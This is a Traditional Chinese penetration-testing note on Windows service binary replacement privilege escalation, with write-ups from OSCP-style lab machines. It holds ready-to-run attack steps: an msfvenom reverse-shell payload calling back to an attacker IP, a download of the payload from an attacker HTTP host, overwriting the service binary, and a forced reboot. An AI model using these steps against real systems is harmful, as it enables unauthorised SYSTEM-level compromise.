# 💥 服務二進位檔替換提權 (service-binary-replacement)

本文件說明 Windows 環境中「服務二進位檔替換 (Service Binary Replacement)」漏洞的成因、檢測方法與常見的利用與繞過技巧。

---

## 🔍 漏洞成因與原理

在 Windows 系統中，許多系統服務或第三方軟體安裝的服務是以高權限帳戶（如 `NT AUTHORITY\SYSTEM` 或 `LocalSystem`）運行。如果這些服務對應的二進位執行檔（`.exe` 檔案本身）或該檔案所在的父資料夾，其 **存取控制清單 (ACL)** 配置不當，導致普通使用者（如 `BUILTIN\Users` 或 `Authenticated Users`）擁有 **修改 (Modify, M)** 或 **完全控制 (Full Control, F)** 的權限。

攻擊者可以直接使用惡意二進位檔（通常是反彈 Shell payload，例如 `msfvenom` 產生的執行檔）替換原有的服務執行檔。當該服務被重啟（或系統重啟服務自動載入）時，系統便會以 `SYSTEM` 權限執行攻擊者上傳的惡意程式，從而實現本地權限提升。

> [!NOTE]
> 此漏洞與「未受引號包圍的服務路徑 (Unquoted Service Path)」不同。後者是利用路徑解析中的空格截斷與順序搜索；而「服務二進位檔替換」則是直接對服務執行檔具有「寫入/修改」權限，直接進行檔案覆寫或替換。

---

## 🛠️ 常見利用與繞過技巧

### 1. 漏洞檢測 / 資訊收集
首先列出所有非 Windows 系統預設資料夾運行的執行中服務，接著使用 `icacls` 檢查該服務執行檔的 ACL 權限：

*   **列出非 Windows 預設路徑之執行中服務 (PowerShell)**：
    ```powershell
    Get-CimInstance -ClassName win32_service | Select Name,State,StartName,PathName | Where-Object {$_.State -like 'Running' -and $_.PathName -notmatch '^"?C:\\Windows\\'}
    ```
*   **WinRM 環境下透過註冊表查詢服務**：
    若 WinRM 阻擋了 WMI/CIM 查詢，可直接從登錄檔列舉非預設服務：
    ```powershell
    Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Services\*" | Where-Object { $_.ImagePath -and $_.ImagePath -notmatch 'system32' -and $_.ImagePath -notmatch '\\SystemRoot\\' -and $_.ImagePath -notmatch '\\Windows\\' -and $_.ImagePath -notmatch 'drivers' -and $_.Start -eq 2 } | Select-Object PSChildName, ImagePath
    ```

*   **檢查特定執行檔的 ACL 權限**：
    ```cmd
    icacls "C:\Program Files\MilleGPG5\GPGService.exe"
    ```
    *若輸出中包含 `BUILTIN\Users:(M)` 或 `BUILTIN\Users:(F)`，代表普通使用者對該二進位檔有寫入與修改權限。*

*   **服務管理與查詢指令 (sc.exe)**：
    除了 PowerShell，也可以使用 Windows 內建的 `sc.exe` 工具來管理與列舉服務配置：
    ```cmd
    # 1. 查詢服務詳細配置 (Query Config)，查看 BINARY_PATH_NAME 與啟動帳戶
    sc.exe qc <ServiceName>
    
    # 2. 查詢服務當前狀態 (Query State)
    sc.exe query <ServiceName>
    
    # 3. 停止服務
    sc.exe stop <ServiceName>
    
    # 4. 啟動服務
    sc.exe start <ServiceName>
    ```

---

### 2. 基本利用方法
1.  **生成惡意二進位檔 (以反彈 Shell 為例)**：
    使用 `msfvenom` 生成對應架構的惡意服務 execution 檔：
    ```bash
    msfvenom -p windows/x64/shell_reverse_tcp LHOST=<KALI_IP> LPORT=<PORT> -f exe -o GPGService.exe
    ```
2.  **暫停目標服務**：
    如果目前用戶擁有重啟服務的權限（或者服務允許普通用戶停止）：
    ```powershell
    net stop GPGOrchestrator
    ```
3.  **上傳並替換執行檔**：
    將原有的服務執行檔備份後，用惡意的 payload 覆蓋它：
    ```powershell
    # 備份原檔案
    move "C:\Program Files\MilleGPG5\GPGService.exe" "C:\Program Files\MilleGPG5\GPGService.exe.bak"
    # 下載或上傳惡意檔案
    iwr http://<KALI_IP>:<HTTP_PORT>/GPGService.exe -o "C:\Program Files\MilleGPG5\GPGService.exe"
    ```
4.  **啟動服務觸發 Payload**：
    ```powershell
    net start GPGOrchestrator
    ```
    在攻擊機端監聽即可收到以 `NT AUTHORITY\SYSTEM` 權限回連的 Shell。

---

### 3. 無法手動重啟服務時的替代方案 (StartMode 與 SeShutdownPrivilege)
若一般使用者對目標服務執行檔具有修改權限，但缺乏 `net stop` / `net start` 的控制權限：
1. 查詢服務啟動模式是否為自動啟動 (`Auto`)：
   ```powershell
   Get-CimInstance -ClassName win32_service | Select-Object Name, StartMode | Where-Object { $_.Name -like '<ServiceName>' }
   ```
2. 檢查使用者是否具有關機/重啟特權 (`SeShutdownPrivilege`)：
   ```cmd
   whoami /priv
   ```
3. 若為 `Auto` 且具備重啟特權，替換二進位檔案後直接重啟整台主機觸發：
   ```cmd
   shutdown /r /t 0
   ```

### 4. 使用 PowerUp.ps1 自動化列舉
```powershell
. .\PowerUp.ps1
Get-ModifiableServiceFile
```

---

# 實戰關聯
*   **靶機應用實例**：
    *   [[../Windows手法/Windows 提權]]（列舉服務發現 XAMPP 之 `mysql` 服務以 `LocalSystem` 權限執行，且執行檔 `C:\xampp\mysql\bin\mysqld.exe` 允許 `BUILTIN\Users` 完全存取 `(F)`。由於無法直接重啟服務，利用該服務為自動啟動且使用者具備 `SeShutdownPrivilege`，替換惡意 `adduser.exe` 後重啟系統，成功新增本機管理員帳號）。
*   **靶機應用實例**：
    *   [[OSCP-B]]（在 192.168.x.151 Windows 獨立主機上取得 `oscp\chris` 權限後，列出非系統服務發現以 `LocalSystem` 權限運行的 `KiteService` 服務。經檢查 `chris` 對其執行路徑 `C:\program files\Kite\KiteService.exe` 具備 `(M)` 修改寫入權限。攻擊者生成惡意的 `KiteService.exe`，替換該執行檔後利用 `net stop`/`net start KiteService` 成功觸發反彈 Shell 取得 `SYSTEM` 權限）。
    *   [[OSCP-C]]（在獲取普通用戶 `tim` 的 winrm shell 後，列舉系統服務發現 `GPGOrchestrator` 以 `LocalSystem` 權限運行，且普通用戶組對其執行檔 `C:\Program Files\MilleGPG5\GPGService.exe` 具有 `(M)` 修改權限。攻擊者生成同名的 msfvenom shell exe，替換原本的執行檔並利用 `net stop`/`net start` 重啟服務，成功取得系統最高的 `SYSTEM` 權限 Shell）。
